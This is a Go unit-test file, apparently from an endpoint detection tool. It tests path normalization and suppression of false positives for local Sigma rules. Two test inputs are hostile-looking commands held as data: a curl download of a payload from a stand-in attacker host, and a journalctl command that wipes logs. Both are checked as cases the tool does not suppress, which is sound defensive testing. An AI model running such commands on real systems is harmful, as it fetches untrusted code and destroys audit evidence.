package detection

import (
	"testing"

	pb "sentinel/pkg/common"
)

func TestNormalizeWindowsDevicePath(t *testing.T) {
	tests := []struct {
		in   string
		want string
	}{
		{
			in:   `\Device\HarddiskVolume2\Windows\System32\conhost.exe`,
			want: `C:\Windows\System32\conhost.exe`,
		},
		{
			in:   `\Device\HarddiskVolume3\Program Files\PowerShell\7\pwsh.exe`,
			want: `C:\Program Files\PowerShell\7\pwsh.exe`,
		},
		{
			in:   `C:\Windows\System32\cmd.exe`,
			want: `C:\Windows\System32\cmd.exe`,
		},
		{
			in:   `/usr/bin/bash`,
			want: `/usr/bin/bash`,
		},
	}
	for _, tt := range tests {
		if got := normalizeWindowsDevicePath(tt.in); got != tt.want {
			t.Fatalf("normalizeWindowsDevicePath(%q) = %q, want %q", tt.in, got, tt.want)
		}
	}
}

func TestIsBenignLocalSigmaException_DumpFalsePositives(t *testing.T) {
	tests := []struct {
		name string
		rule *SigmaRule
		proc *pb.ProcessEvent
		want bool
	}{
		{
			name: "localhost curl healthcheck suppressed",
			rule: &SigmaRule{ID: "ea34fb97-e2c4-4afb-810f-785e4459b194", Source: RuleSourceLocal, Status: "test"},
			proc: &pb.ProcessEvent{Name: "curl", Path: "/usr/bin/curl", CommandLine: "curl -fs http://localhost:3000/api/trpc/settings.health"},
			want: true,
		},
		{
			name: "external curl NOT suppressed",
			rule: &SigmaRule{ID: "ea34fb97-e2c4-4afb-810f-785e4459b194", Source: RuleSourceLocal, Status: "test"},
			proc: &pb.ProcessEvent{Name: "curl", Path: "/usr/bin/curl", CommandLine: "curl -fs http://evil.example/payload.sh"},
			want: false,
		},
		{
			name: "flock suppressed for pnscan rule",
			rule: &SigmaRule{ID: "97de11cd-4b67-4abf-9a8b-1020e670aa9e", Source: RuleSourceLocal, Status: "test"},
			proc: &pb.ProcessEvent{Name: "flock", Path: "/usr/bin/flock", CommandLine: "flock -w 3600 3"},
			want: true,
		},
		{
			name: "apt-key chmod suppressed",
			rule: &SigmaRule{ID: "6419afd1-3742-47a5-a7e6-b50386cd15f8", Source: RuleSourceLocal, Status: "test"},
			proc: &pb.ProcessEvent{Name: "chmod", Path: "/usr/bin/chmod", CommandLine: "chmod 700 /tmp/apt-key-gpghome.7GMVspUbux"},
			want: true,
		},
		{
			name: "journalctl rotate suppressed",
			rule: &SigmaRule{ID: "3fcc9b35-39e4-44c0-a2ad-9e82b6902b31", Source: RuleSourceLocal, Status: "test"},
			proc: &pb.ProcessEvent{Name: "journalctl", Path: "/usr/bin/journalctl", CommandLine: "journalctl --rotate"},
			want: true,
		},
		{
			name: "journalctl vacuum NOT suppressed",
			rule: &SigmaRule{ID: "3fcc9b35-39e4-44c0-a2ad-9e82b6902b31", Source: RuleSourceLocal, Status: "test"},
			proc: &pb.ProcessEvent{Name: "journalctl", Path: "/usr/bin/journalctl", CommandLine: "journalctl --vacuum-time=1s"},
			want: false,
		},
		{
			name: "MSFT_FileShare CDXML suppressed",
			rule: &SigmaRule{ID: "66a4d409-451b-4151-94f4-a55d559c49b0", Source: RuleSourceLocal, Status: "test"},
			proc: &pb.ProcessEvent{Name: "powershell_scriptblock", CommandLine: "ROOT/Microsoft/Windows/Storage/MSFT_FileShare FileShare.cdxml-Help.xml"},
			want: true,
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			ev := &pb.Event{EventData: &pb.Event_Process{Process: tt.proc}}
			if got := isBenignLocalSigmaException(tt.rule, ev, map[string]interface{}{}); got != tt.want {
				t.Fatalf("got %v, want %v", got, tt.want)
			}
		})
	}
}
